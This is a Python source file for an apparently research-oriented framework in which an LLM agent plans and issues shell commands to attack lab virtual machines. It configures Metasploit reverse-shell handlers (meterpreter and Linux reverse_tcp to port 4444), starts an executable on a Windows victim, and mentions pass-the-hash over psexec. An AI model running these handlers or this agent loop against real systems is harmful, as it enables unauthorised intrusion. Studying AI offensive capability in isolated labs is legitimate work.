import os
import sys
import re
import urllib
from pathlib import Path
import argparse
# from urllib.request import urlopen
from dotenv import load_dotenv
from termcolor import colored
import openai
sys.path.append("../langchain")
sys.path.append("../thinkgpt")
from thinkgpt.llm import ThinkGPT
import tiktoken
# from bs4 import BeautifulSoup
from spinner import Spinner
from exceptions import InvalidLLMResponseError
import json
import time
import winrm
from openai.embeddings_utils import get_embedding, cosine_similarity
import pandas as pd
import pickle
from prompt_template import *
from utils import *

BASE_DIR = os.path.dirname(os.path.abspath(__file__))

class Autoattacker:
    def __init__(self, agent_model: str, summarizer_model: str, objective: str, max_context_size: int, max_memory_item_size: int, debug: bool = False, parser: bool = False, experience: bool = False, temp=0.0, exp_db=None, ORDER_FILE_PATH=None):
        print("autoattacker: ", agent_model)
        if MODEL == "QWEN":
            from thinkgpt.llm_qwen import ThinkGPT_Qwen as LLMClass
            self.agent = LLMClass(model_name=agent_model, openrouter_api_key=openrouter_api_key, temp=temp)
            self.summarizer = LLMClass(model_name=summarizer_model, openrouter_api_key=openrouter_api_key, temp=0.0)
            self.observation_parser = LLMClass(model_name=agent_model, openrouter_api_key=openrouter_api_key, temp=0.0)

        elif MODEL == "CLAUDE":
            from thinkgpt.llm_claude import ThinkGPT_Claude as LLMClass
            self.agent = LLMClass(
                model_name=agent_model,
                aws_access_key_id=aws_access_key_id,
                aws_secret_access_key=aws_secret_access_key,
                region_name=aws_region_name,
                temp=temp
            )
            self.summarizer = LLMClass(
                model_name=summarizer_model,
                aws_access_key_id=aws_access_key_id,
                aws_secret_access_key=aws_secret_access_key,
                region_name=aws_region_name,
                temp=0.0
            )
            self.observation_parser = LLMClass(
                model_name=agent_model,
                aws_access_key_id=aws_access_key_id,
                aws_secret_access_key=aws_secret_access_key,
                region_name=aws_region_name,
                temp=0.0
            )

        else:
            self.agent = ThinkGPT(model_name=agent_model, request_timeout=600, verbose=False, temp=temp)
            self.summarizer = ThinkGPT(model_name=summarizer_model, request_timeout=600, verbose=False, temp=0.0)
            self.observation_parser = ThinkGPT(model_name=agent_model, request_timeout=600, verbose=False, temp=0.0)

        self.exp_db = exp_db
        self.objective = objective
        self.max_context_size = max_context_size
        self.max_memory_item_size = max_memory_item_size
        self.debug = debug
        self.parser = parser
        self.experience = experience
        self.ORDER_FILE_PATH = ORDER_FILE_PATH
        self.threshold = 0.7

        self.summarized_history = ""
        self.criticism = ""
        self.thought = ""
        self.proposed_command_type = ""
        self.proposed_command = ""
        self.raw = ''
        self.shell = ""
        self.account = ""
        self.ip_addr = ""
        self.next_step = ""

        self.COST = False
        self.input_cost_file = os.path.join(BASE_DIR, "input_cost.txt")
        self.output_cost_file = os.path.join(BASE_DIR, "output_cost.txt")

        # Initialize logging systems (set later by main())
        self.session_id = None
        self.os_logger = None
        self.time_tracker = None

        # Autoattacker.__init__ - Initialize token encoding
        try:
            self.encoding = tiktoken.encoding_for_model(self.agent.model_name)
        except KeyError:
            # For Claude/Anthropic models and other non-OpenAI models, use cl100k_base
            if "claude" in self.agent.model_name.lower() or "anthropic" in self.agent.model_name.lower():
                # Claude models use similar tokenization to GPT-4, cl100k_base is a good approximation
                self.encoding = tiktoken.get_encoding("cl100k_base")
            else:
                print(f"[WARN] Unknown model for tiktoken: {self.agent.model_name}, using cl100k_base encoding.")
                self.encoding = tiktoken.get_encoding("cl100k_base")

    def set_logging_systems(self, session_id: str, os_logger=None, time_tracker=None):
        """Set logging systems after initialization"""
        self.session_id = session_id
        self.os_logger = os_logger
        self.time_tracker = time_tracker

        # Wrap LLM instances with time tracking if enabled
        if time_tracker:
            self.agent = time_tracker.wrap_llm(self.agent, "agent")
            self.summarizer = time_tracker.wrap_llm(self.summarizer, "summarizer")
            self.observation_parser = time_tracker.wrap_llm(self.observation_parser, "observation_parser")
            print("[Autoattacker] LLM instances wrapped with time tracking")


    def __update_memory(self, action: str, observation: str, update_summary: bool = True):
        if self.parser == True:
            data = {
                "name": "John",
                "age": 30,
                "city": "New York"
            }

            json_string = json.dumps(data)
            observation = self.observation_parser.predict(
                prompt=OBSERVATION_PROMPT.format(observation=observation) #, #json_string=json_string)
            )
            print("observation: ", observation)
            self.obs = observation
        if len(self.encoding.encode(observation)) > self.max_memory_item_size:
            observation = self.summarizer.chunked_summarize(
                observation, self.max_memory_item_size,
                instruction_hint=OBSERVATION_SUMMARY_HINT
                )
            if self.COST == True:
                with open(self.input_cost_file, 'a+', encoding='utf-8') as f: f.write(observation+OBSERVATION_SUMMARY_HINT+'\n')
                with open(self.output_cost_file, 'a+', encoding='utf-8') as f: f.write(observation+'\n')

        # if "memorize_thoughts" in action:
        #     new_memory = f"ACTION:\nmemorize_thoughts\nTHOUGHTS:\n{observation}\n"
        # else:
        new_memory = f"ACTION:\n{action}\nRESULT:\n{observation}\n"

        if update_summary:
            self.summarized_history = self.summarizer.summarize(
                f"Current summary:\n{self.summarized_history}\nAdd to summary:\n{new_memory}",
                self.max_memory_item_size,
                instruction_hint=HISTORY_SUMMARY_HINT
                )
            if self.COST == True:
                with open(self.input_cost_file, 'a+', encoding='utf-8') as f: f.write(f"Current summary:\n{self.summarized_history}\nAdd to summary:\n{new_memory}"+HISTORY_SUMMARY_HINT+'\n')
                with open(self.output_cost_file, 'a+', encoding='utf-8') as f: f.write(self.summarized_history+'\n')

        # print("new_memory", new_memory)
        # print("self.summarized_history", self.summarized_history)
        self.agent.memorize(new_memory)

    def __get_context(self) -> str:
        summary_len = len(self.encoding.encode(self.summarized_history))
        action_buffer = "\n".join(
            self.agent.remember( # concepts can be feed to search related memories
                limit=32, # how many latest memories to include
                sort_by_order=True,
                max_tokens=self.max_context_size - summary_len))
        context = f"SUMMARY\n{self.summarized_history}\nPREV ACTIONS:\n{action_buffer}"
        self.next_step = self.agent.predict(prompt=NEXT_STEP.format(objective=self.objective, context=context))
        if self.COST == True:
            with open(self.input_cost_file, 'a+', encoding='utf-8') as f: f.write(NEXT_STEP.format(objective=self.objective, context=context)+'\n')
            with open(self.output_cost_file, 'a+', encoding='utf-8') as f: f.write(context+'\n')

        return context

    def think(self, select_k=3):
        # Track think operation if time tracking is enabled
        if self.time_tracker:
            with self.time_tracker.track_operation("think", metadata={"select_k": select_k}):
                self._think_impl(select_k)
        else:
            self._think_impl(select_k)

    def _think_impl(self, select_k=3):
        """Implementation of think logic"""
        context = self.__get_context() # find the latest memories

        if self.debug:
            print("=======think context=========")
            print(context)
            print("=======think context=========")


        # add selection
        if (self.experience == True): # & (self.thought != ""):
            print("self.next_step", self.next_step)
            self.exp = self.search_docs(self.next_step, top_n=select_k)
            # print(self.exp)
            response_text = self.agent.predict(prompt = PROMPT.format(context=context, objective=self.objective, experience=self.exp))
            if self.COST == True:
                with open(self.input_cost_file, 'a+', encoding='utf-8') as f: f.write(PROMPT.format(context=context, objective=self.objective, experience=self.exp)+'\n')
                with open(self.output_cost_file, 'a+', encoding='utf-8') as f: f.write(response_text+'\n')

            self.exp.append(response_text)
            print("self.exp: ", self.exp)
            # select
            response_index = self.agent.select_chain.predict(question="Which command is the best one for the next step based on the instruction hint and the task objective? ONLY RETURN ONE INDEX OF THE CHOICE! Ranging FORM 0 to 3.", options=self.exp, instruction_hint=self.objective+'\n'+context, num_choices=1)
            if self.COST == True:
                with open(self.input_cost_file, 'a+', encoding='utf-8') as f: f.write("Which command is the best one for the next step based on the instruction hint and the task objective? ONLY RETURN ONE INDEX OF THE CHOICE! Ranging FORM 0 to 3."+str(self.exp)+self.objective+'\n')
                with open(self.output_cost_file, 'a+', encoding='utf-8') as f: f.write(str(response_index)+'\n')

            print("response_index: ", response_index)
            if response_index.isdigit():
                temp_index = max(0, min(int(response_index), select_k))
                response = self.exp[temp_index]
            else:
                for s in self.exp:
                    if re.search(response_index, s):
                        response = s
                        break
                    response = '<c>'+response_index+'<c>'
            # if response == response_text:
            #     print("\n**************choose the predicted one.\n")
            # exit()

        else:
            with open(os.path.join(BASE_DIR, 'prompt.txt'), 'a+', encoding='utf-8') as f:
                # print("==================prompt===============")
                f.write("==================prompt===============\n")
                f.write(PROMPT.format(context=context, objective=self.objective)+'\n')
            response = self.agent.predict(prompt=PROMPT.format(context=context, objective=self.objective))
            if self.COST == True:
                with open(self.input_cost_file, 'a+', encoding='utf-8') as f: f.write(PROMPT.format(context=context, objective=self.objective)+'\n')
                with open(self.output_cost_file, 'a+', encoding='utf-8') as f: f.write(response+'\n')

        if self.debug:
            print("========RAW RESPONSE======")
            print(response)
            print("========RAW RESPONSE======")

        self.raw = response
        PATTERN = r'^<r>(.*?)</r><t>(.*?)</t><c>(.*?)</c>'

        try:
            match = re.search(PATTERN, response, flags=re.DOTALL | re.MULTILINE)
            _thought = match[1]
            _command_type = match[2]
            _command = match[3]
            if not _command_type in ['execute_shell', 'done']:
                raise InvalidLLMResponseError from exc
        except Exception as exc:
            raise InvalidLLMResponseError from exc

        # Remove unwanted code formatting backticks
        _command = _command.replace("```", "")

        self.thought = _thought
        self.proposed_command_type = _command_type
        self.proposed_command = _command

    def search_docs(self, user_query, top_n=3):
        exp_db = self.exp_db
        embedding = get_embedding(
            user_query,
            engine="text-embedding-ada-002"
        )
        exp_db["similarities"] = exp_db.ada_v2.apply(lambda x: cosine_similarity(x, embedding))

        res = exp_db.sort_values("similarities", ascending=False).head(top_n)
        if self.debug:
            print(res[['c_data', 'similarities']])

        # res = res[res['similarities'] > self.threshold]

        result= []

        for index, row in res.iterrows():
            result.append("<r>{}</r><t>execute_shell</t><c>\n{}\n\n</c>".format(row["r_data"], row['c_data']))
        return result

    def defense_report(self):
        context = self.__get_context()

        response_text = self.agent.predict(
            prompt=DEFENSE_REPORT.format(context=context)
        )

        return response_text

    def exp_conclude(self):
        context = self.__get_context()
        print('\n==========exp context================\n')
        print(context)
        print('\n==========exp context================\n')

        response_text = self.agent.predict(prompt=EXP_HINT.format(context=context))

        return context, response_text

    def read_mind(self) -> tuple:
        _command = self.proposed_command
        # .replace("\n", "\\n") if len(self.proposed_command) < 64\
        #     else f"{self.proposed_command[:64]}...".replace("\n", "\\n")
        return (self.thought, self.proposed_command_type, _command)

    def get_status(self, LOG, file_path, log_file_path, MEMORY_UPDATE=True):
        # Start timing command execution
        cmd_start_time = time.time() if self.time_tracker else None

        while True:
            time.sleep(1)
            with open(file_path, 'rb') as f:
                try:  # catch OSError in case of a one line file
                    f.seek(-2, os.SEEK_END)
                    while f.read(1) != b'\n':
                        f.seek(-2, os.SEEK_CUR)
                except OSError:
                    f.seek(0)
                last_line = f.readline().decode()
            # print("last_line: ", last_line)
            data = json.loads(last_line)
            if (data['type'] == 'status'):
                # Command execution completed
                if self.time_tracker and cmd_start_time:
                    cmd_end_time = time.time()
                    cmd_duration_ms = (cmd_end_time - cmd_start_time) * 1000
                    self.time_tracker.log_command_execution(
                        command=self.proposed_command,
                        duration_ms=cmd_duration_ms,
                        success=True
                    )

                # Capture OS state if OS logging is enabled
                if self.os_logger:
                    self.os_logger.capture_state(
                        event_type="command_completed",
                        metadata={
                            "command": self.proposed_command,
                            "command_type": self.proposed_command_type
                        }
                    )

                self.obs = data['obs']
                print(data)
                self.__update_memory(f"{self.proposed_command_type}\n{self.proposed_command}", self.obs)
                if LOG == True:
                    with open(log_file_path, 'a+', encoding='utf-8') as f:
                        f.write('\n' + last_line)
                return True

    def env_reset(self, LOG, ORDER_FILE_PATH, log_file_path, Kali_VM_Name, Win10_VM_Name, WinServer, task_type='windows'):
        # reset kali and victim win10
        if task_type == 'windows':
            host = os.getenv("HYPERVISOR_HOST")
            username = os.getenv("HYPERVISOR_USERNAME")
            password = os.getenv("HYPERVISOR_PASSWORD")
            victim_cred_path = os.getenv("VICTIM_CRED_PATH")
            session = winrm.Session(host, auth=(username, password))
            # print(session)
            # # reset kali
            # result = session.run_ps("hostname")
            # check_ps(result)
            # ps_reset = f"""
            # $vmName = "Kali"
            # Stop-VM $vmName
            # $vmName | GET-VM | GET-VMSnapshot –Name "{Kali_VM_Name}" | RESTORE-VMSnapshot –confirm:$False
            # Start-VM $vmName
            # """
            # result = session.run_ps(ps_reset)
            # print("Kali Linux Reset: ")
            # check_ps(result)
            # start c2
            record = {
                "index": 0,
                "type": "reset",
                "thought": "reset the environment",
                "command_type": "execute_shell",
                "command": "msfconsole -x 'use multi/handler\n set payload windows/x64/meterpreter/reverse_tcp\n set LHOST 192.169.101.2\n set LPORT 4444\n run\n'\n",
                # "command": "nohup msfconsole -x 'use multi/handler; set payload windows/x64/meterpreter/reverse_tcp; set LHOST 192.169.101.2; set LPORT 4444; set ExitOnSession false; exploit -j -z; exit -y' > /tmp/msf.log 2>&1 &\nsleep 5\necho 'Handler started in background'\n",
                "raw": ""
            }
            # record = {
            #     "index": 0,
            #     "type": "reset",
            #     "thought": "reset the environment",
            #     "command_type": "execute_shell",
            #     "command": "msfconsole -x 'use multi/handler\n set payload windows/x64/meterpreter/reverse_tcp\n set LHOST 192.169.100.233\n set LPORT 4444\n run\n'\n",
            #     "raw": ""
            # }

            self.proposed_command_type = "execute_shell"
            self.proposed_command = "use multi/handler\n set payload windows/x64/meterpreter/reverse_tcp\n set LHOST 192.169.101.2\n set LPORT 4444\n run\n"
            # self.proposed_command = "use multi/handler\n set payload windows/x64/meterpreter/reverse_tcp\n set LHOST 192.169.100.233\n set LPORT 4444\n run\n"
            record = json.dumps(record)
            print("record, ", record)
            # record = ''.join(filter(str.isalnum, record))

            with open(ORDER_FILE_PATH, 'w') as f:
                f.write(record)
            if LOG == True:
                with open(log_file_path, 'a+', encoding='utf-8') as f:
                    f.write(record)

            # execute this for file_writing
            # reset victim
            ps_reset = f"""
            $vmName = "Win10"
            Stop-VM $vmName
            $vmName | GET-VM | GET-VMSnapshot –Name "{Win10_VM_Name}" | RESTORE-VMSnapshot –confirm:$False
            Start-VM $vmName
            """
            result = session.run_ps(ps_reset)

            print("Victim Win10 Reset: ")
            check_ps(result)
            # execute the malware
            time.sleep(10)
            # self.get_status(LOG, ORDER_FILE_PATH, log_file_path)  # Don't wait for handler - it runs forever as background job
            ########

            # Always run something.exe on Win10 (the initial victim)
            print("Initiating something.exe on Win10")
            ps_win10 =f"""
            $cred = Import-Clixml "{victim_cred_path}"
            Invoke-Command -VMName Win10 -ScriptBlock {{ Start-Process -FilePath "C:\\Users\\Administrator\\Documents\\something.exe" -PassThru }} -credential $cred
            """
            result = session.run_ps(ps_win10)
            print("Result of Win10 something.exe:", result)
            check_ps(result)

            # WinServer doesn't need anything - it's the PTH target, attacked via psexec
            if WinServer:
                print("WinServer is PTH target - no payload needed, will be attacked via pass-the-hash")
            # self.get_status(LOG, ORDER_FILE_PATH, log_file_path)
        elif task_type == 'msf':
            record = {
                "index": 0,
                "type": "reset_msf",
                "thought": "reset the environment",
                "command_type": "execute_shell",
                "command": "msfconsole -q",
                "raw": ""
            }
            self.proposed_command_type = "execute_shell"
            self.proposed_command = "msfconsole -q"
            record = json.dumps(record)
            print("record, ", record)
            # record = ''.join(filter(str.isalnum, record))

            with open(ORDER_FILE_PATH, 'w') as f:
                f.write(record)
            if LOG == True:
                with open(log_file_path, 'a+', encoding='utf-8') as f:
                    f.write(record)
        elif task_type == 'linux':
            record = {
                "index": 0,
                "type": "reset_linux",
                "thought": "reset the environment",
                "command_type": "execute_shell",
                "command": "msfconsole -x 'use multi/handler\n set payload linux/x64/shell/reverse_tcp\n set LHOST 192.169.101.2\n set LPORT 4444\n run\n'\n",
                "raw": ""
            }
            # record = {
            #     "index": 0,
            #     "type": "reset_linux",
            #     "thought": "reset the environment",
            #     "command_type": "execute_shell",
            #     "command": "msfconsole -x 'use multi/handler\n set payload linux/x64/shell/reverse_tcp\n set LHOST 192.169.100.233\n set LPORT 4444\n run\n'\n",
            #     "raw": ""
            # }
            self.proposed_command_type = "execute_shell"
            self.proposed_command = "use multi/handler\n set payload linux/x64/shell/reverse_tcp\n set LHOST 192.169.101.2\n set LPORT 4444\n run\n"
            # self.proposed_command = "use multi/handler\n set payload linux/x64/shell/reverse_tcp\n set LHOST 192.169.100.233\n set LPORT 4444\n run\n"
            record = json.dumps(record)
            print("record, ", record)
            with open(ORDER_FILE_PATH, 'w') as f:
                f.write(record)
            if LOG == True:
                with open(log_file_path, 'a+', encoding='utf-8') as f:
                    f.write(record)
        return

    def assign_commands(self, ORDER_FILE_PATH, counter, thought, command_type, command):
        record = {
            "index": counter,
            "type": "order",
            "thought": thought,
            "command_type": command_type,
            "command": command,
            "raw": self.raw,
            "obs": self.obs
        }
        record = json.dumps(record)
        print("record", record)
        with open(ORDER_FILE_PATH, 'a+', encoding='utf-8') as f:
            f.write('\n' + record)
        return record

def parse_arguments():
    """Parse command-line arguments for Autoattacker"""
    parser = argparse.ArgumentParser(description='Autoattacker Framework - Automated Penetration Testing')

    # OS-level logging
    parser.add_argument('--osl', '--os-logging', action='store_true',
                        help='Enable OS-level logging (pcap, event logs, system metrics)')
    parser.add_argument('--log-level', type=str,
                        choices=['minimal', 'standard', 'full'],
                        default='standard',
                        help='OS logging detail level (default: standard)')
    parser.add_argument('--log-attacker', action='store_true', default=True,
                        help='Collect logs from attacker (Kali) side (default: True)')
    parser.add_argument('--log-victim', action='store_true', default=True,
                        help='Collect logs from victim (Win10/Ubuntu) side (default: True)')
    parser.add_argument('--no-log-attacker', dest='log_attacker', action='store_false',
                        help='Disable attacker-side logging')
    parser.add_argument('--no-log-victim', dest='log_victim', action='store_false',
                        help='Disable victim-side logging')

    # Time tracking
    parser.add_argument('--time-track', action='store_true',
                        help='Enable detailed time tracking for LLM and commands')

    return parser.parse_args()


def main(MODEL, task_name, args=None):
    # Load environment variables
    LOG = get_bool_env("LOG")
    DEFENSE_REPORT = get_bool_env("DEFENSE_REPORT")
    ENV_RESET = get_bool_env("ENV_RESET")
    TASK_PATH = os.getenv("TASK_PATH")
    PROMPT_USER = get_bool_env("PROMPT_USER")
    ORDER_FILE_PATH = os.getenv("ORDER_FILE_PATH")
    EXP_DATA_PATH = os.getenv("EXP_DATA_PATH")
    WORK_DIR = os.getenv("WORK_DIR")

    # Get logging flags from args if provided
    OSL = args.osl if args else False
    TIME_TRACK = args.time_track if args else False
    LOG_LEVEL = args.log_level if args else 'standard'
    LOG_ATTACKER = args.log_attacker if args else True
    LOG_VICTIM = args.log_victim if args else True

    # Debug: Print logging configuration
    print("=" * 80)
    print(f"[Logging Config] OS-Level Logging (--osl): {'ENABLED' if OSL else 'DISABLED'}")
    print(f"[Logging Config] Time Tracking (--time-track): {'ENABLED' if TIME_TRACK else 'DISABLED'}")
    if OSL:
        print(f"[Logging Config] Log Level: {LOG_LEVEL}")
        print(f"[Logging Config] Log Attacker (Kali): {LOG_ATTACKER}")
        print(f"[Logging Config] Log Victim (Win10): {LOG_VICTIM}")
    else:
        print("[Logging Config] To enable OS logging, run with: python autoattacker.py --osl")
    print("=" * 80)

    # Load task data
    with open(TASK_PATH, 'r') as f:
        task_data = json.load(f)
    task_info = task_data[task_name]
    print(task_info)
    task_info["model"] = MODEL
    MAX_STEP = task_info["failure_requirement"]["max_interaction"]
    OBJECTIVE = task_info["objective"]
    Kali_VM_Name = task_info["set_up"]["Kali"]
    Win10_VM_Name = task_info["set_up"]["Victim_Win10"]
    WinServer = task_info["set_up"]["WinServer"]
    temperature= task_info["set_up"]['temperature']
    EXPERIENCE = task_info["set_up"]['experience']
    DATABASE_PATH= task_info["set_up"]['database']
    task_type=task_info["set_up"]['task_type']



    # if work_dir is None or not work_dir:
    #     # work_dir = os.path.join(Path.home(), "autoattacker")
    #     print("work_dir")
    if not os.path.exists(WORK_DIR):
        os.makedirs(WORK_DIR)
    print(f"Working directory is {WORK_DIR}")
    try:
        os.chdir(WORK_DIR)
    except FileNotFoundError:
        print("Directory doesn't exist. Set WORK_DIR to an existing directory or leave it blank.")
        sys.exit(0)

    # need to update if the databse is  too large
    with open(DATABASE_PATH, 'rb') as file:
        example_database = pickle.load(file)

    autoattacker = Autoattacker(
        os.getenv("MODEL"),
        os.getenv("SUMMARIZER_MODEL"),
        OBJECTIVE,
        int(os.getenv("MAX_CONTEXT_SIZE")),
        int(os.getenv("MAX_MEMORY_ITEM_SIZE")),
        get_bool_env("DEBUG"),
        get_bool_env("PARSER"),
        EXPERIENCE,
        temperature,
        example_database,
        ORDER_FILE_PATH
    )

    # Generate unified session ID for synchronized logging
    session_id = time.strftime("%Y%m%d-%H%M%S")
    task_info_dict = task_data[task_name]  # Keep original dict for later use
    task_info = json.dumps(task_info_dict)

    # Initialize logging systems conditionally
    os_logger = None
    time_tracker = None

    if LOG == True:
        log_file_path = WORK_DIR + '\\log' + session_id +'_'+ task_name +'.txt'
        with open(log_file_path, 'w') as f:
            f.write(task_info + '\n')
            f.write(PROMPT)
            f.write("\n")
    else:
        log_file_path = None

    # Create WinRM session for OS logging (if OSL enabled)
    winrm_session_for_logging = None
    if OSL and LOG_VICTIM:
        try:
            import winrm
            # Connect to hypervisor for VM control
            # Note: The user account must have permissions to access Hyper-V
            hypervisor_host = os.getenv("HYPERVISOR_HOST")
            winrm_session_for_logging = winrm.Session(
                hypervisor_host,
                auth=(os.getenv("HYPERVISOR_USERNAME"), os.getenv("HYPERVISOR_PASSWORD"))
            )
            print(f"[OS Logging] WinRM session established to hypervisor ({hypervisor_host})")
            print(f"[OS Logging] Note: If PCAP files don't copy, run manual_copy_pcap.ps1 as Administrator")
        except Exception as e:
            print(f"[OS Logging] Warning: Could not establish WinRM session: {e}")
            print(f"[OS Logging] Victim logging will be limited")

    # Initialize OS-level logger if --osl flag is set (but don't start capture yet)
    if OSL:
        print(f"[OS Logging] Enabled with level={LOG_LEVEL}, attacker={LOG_ATTACKER}, victim={LOG_VICTIM}")
        print(f"[OS Logging] Will start capture after VM reset completes")
        os_logger = None  # Initialize after reset
    else:
        os_logger = None

    # Initialize time tracker if --time-track flag is set
    if TIME_TRACK:
        print(f"[Time Tracking] Enabled")
        try:
            from logging_system.performance_tracker import PerformanceTracker
            time_tracker = PerformanceTracker(
                session_id=session_id,
                task_name=task_name,
                work_dir=WORK_DIR
            )
            print(f"[Time Tracking] Initialized. Metrics will be saved with session_id: {session_id}")
        except ImportError as e:
            print(f"[Time Tracking] ERROR: Could not import performance_tracker: {e}")
            print("[Time Tracking] Continuing without time tracking...")
            time_tracker = None

    autoattacker.log_file_path = log_file_path
    autoattacker.LOG = LOG

    # Set logging systems on the autoattacker instance (time_tracker only for now)
    autoattacker.set_logging_systems(session_id, None, time_tracker)

    if ENV_RESET:
        # Captured before env_reset() sends the msfconsole reset command, since
        # env_reset() then blocks for the Win10 VM revert (tens of seconds) before
        # OSLevelLogger.start_capture() runs below - using time.time() from inside
        # start_capture() would put the Kali auditd window's start after msfconsole
        # has already launched, missing its own execve every time.
        kali_reset_start_time = time.time()
        autoattacker.env_reset(LOG, ORDER_FILE_PATH, log_file_path, Kali_VM_Name, Win10_VM_Name, WinServer, task_type)
    else:
        kali_reset_start_time = None
        # autoattacker.agent_reset(LOG, ORDER_FILE_PATH, log_file_path, Kali_VM_Name, Win10_VM_Name)
        pass
    command_type = None
    print("==== finish resetting environment =====")

    # NOW start OS logging after VM is reset and ready
    if OSL:
        try:
            from logging_system.os_logger import OSLevelLogger
            os_logger = OSLevelLogger(
                session_id=session_id,
                task_name=task_name,
                log_level=LOG_LEVEL,
                log_attacker=LOG_ATTACKER,
                log_victim=LOG_VICTIM,
                work_dir=WORK_DIR,
                task_info=task_info_dict,
                winrm_session=winrm_session_for_logging,
                order_file_path=ORDER_FILE_PATH,
                attacker_start_time=kali_reset_start_time
            )
            print(f"[OS Logging] Starting capture after VM reset...")
            os_logger.start_capture()
            print(f"[OS Logging] Capture started. Logs will be saved with session_id: {session_id}")

            # Update autoattacker with os_logger
            autoattacker.set_logging_systems(session_id, os_logger, time_tracker)
        except ImportError as e:
            print(f"[OS Logging] ERROR: Could not import os_logger: {e}")
            print("[OS Logging] Continuing without OS-level logging...")
            os_logger = None
        except Exception as e:
            print(f"[OS Logging] ERROR: {e}")
            print("[OS Logging] Continuing without OS-level logging...")
            os_logger = None

    counter = 0
    while True:
        if counter > MAX_STEP:
            print(f'failed and reached the max step {MAX_STEP}.')
            # Finalize logging before exit
            if time_tracker:
                time_tracker.export_metrics()
            if os_logger:
                os_logger.stop_capture()
            return
        if autoattacker.get_status(LOG, ORDER_FILE_PATH, log_file_path):
            counter += 1

            # Start iteration tracking
            if time_tracker:
                time_tracker.start_iteration(counter)

            time.sleep(1)
            try:
                print("thinking...")
                with Spinner():
                    autoattacker.think()
            except InvalidLLMResponseError:
                print(colored("Invalid LLM response, retrying...", "red"))
                continue
            (thought, command_type, command) = autoattacker.read_mind()
            print(colored(f"Autoattacker: {thought}\nCmd_type: {command_type}, Cmd: {command}", "cyan"))

            record = autoattacker.assign_commands(ORDER_FILE_PATH, counter, thought, command_type, command)

            # End iteration tracking
            if time_tracker:
                time_tracker.end_iteration()

            # record = {
            #     "index": counter,
            #     "type": "order",
            #     "thought": thought,
            #     "command_type": command_type,
            #     "command": command,
            #     "raw": autoattacker.raw,
            #     "obs": autoattacker.obs
            #     # "exp": autoattacker.exp
            # }
            # record = json.dumps(record)
            # print("record", record)
            # with open(ORDER_FILE_PATH, 'a+') as f:
            #     f.write('\n' + record)
        if LOG == True:
            with open(log_file_path, 'a+') as f:
                f.write('\n' + record)


        if command_type == "done":
            print("Task is completed.")

            # Finalize logging systems
            if time_tracker:
                print("[Time Tracking] Exporting metrics...")
                time_tracker.export_metrics()

            if os_logger:
                print("[OS Logging] Stopping capture and exporting logs...")
                os_logger.stop_capture()

            # summarize the experience
            if DEFENSE_REPORT == True:
                response = autoattacker.defense_report()
                if LOG == True:
                    with open(log_file_path, 'a+') as f:
                        f.write('\ndefense report\n' + response)
            # if (EXPERIENCE == True) &
            # if (LOG == True):
            #     context, response = autoattacker.exp_conclude()
            #     with open(log_file_path, 'a+') as f:
            #         f.write('\n===Experience Summary===\n' + context + '\n' + response)
            return

        # elif PROMPT_USER:
        #     user_input = input('Press enter to continue or abort this action by typing feedback: ')
    return


if __name__ == "__main__":
    # Parse command-line arguments (for logging flags only)
    args = parse_arguments()

    # MODEL and task_name are hardcoded - manually edit these values
    # MODEL = 'GPT-4'
    # MODEL = 'QWEN'
    MODEL = 'CLAUDE'
    # MODEL = 'GPT-3.5'

    task_name = 'file_writing'  # add the task list name/add in the readme.md

    print(f"[Config] MODEL={MODEL}, task={task_name}")

    if MODEL == 'GPT-4':
        # GPT-4
        load_dotenv(".env_4")
        openai.api_key = os.getenv("OPENAI_API_KEY")
        # openai.api_type = "azure"
        # openai.api_base = "https://stg-ap-gptgrader.openai.azure.com/" # GPT-4
        # openai.api_version = "2023-07-01-preview"

        # openai.api_base = "https://api.openai.com/v1"
    elif MODEL == 'GPT-3.5':
        # GPT-3.5
        load_dotenv(".env_35")
        openai.api_key = os.getenv("OPENAI_API_KEY")
        # openai.api_type = "azure"
        # openai.api_base = "https://stg-mc-openai-api.openai.azure.com/"
        # openai.api_version = "2023-03-15-preview"
    elif MODEL == "QWEN":
        load_dotenv(".env_qwen")
        openrouter_api_key = os.getenv("OPENROUTER_API_KEY")
    elif MODEL == "CLAUDE":
        # Claude via AWS Bedrock
        load_dotenv(".env_claude")
        aws_access_key_id = os.getenv("AWS_ACCESS_KEY_ID")
        aws_secret_access_key = os.getenv("AWS_SECRET_ACCESS_KEY")
        aws_region_name = os.getenv("AWS_REGION_NAME", "us-east-1")

        # Load OpenAI key for embeddings (experience feature) if not already set
        if not os.getenv("OPENAI_API_KEY"):
            load_dotenv(".env_4", override=False)  # Load GPT-4 env for OpenAI key
            openai.api_key = os.getenv("OPENAI_API_KEY")
    else:
        print("wrong model.")
        exit()
    # print(openai.api_key)
    main(MODEL, task_name, args)

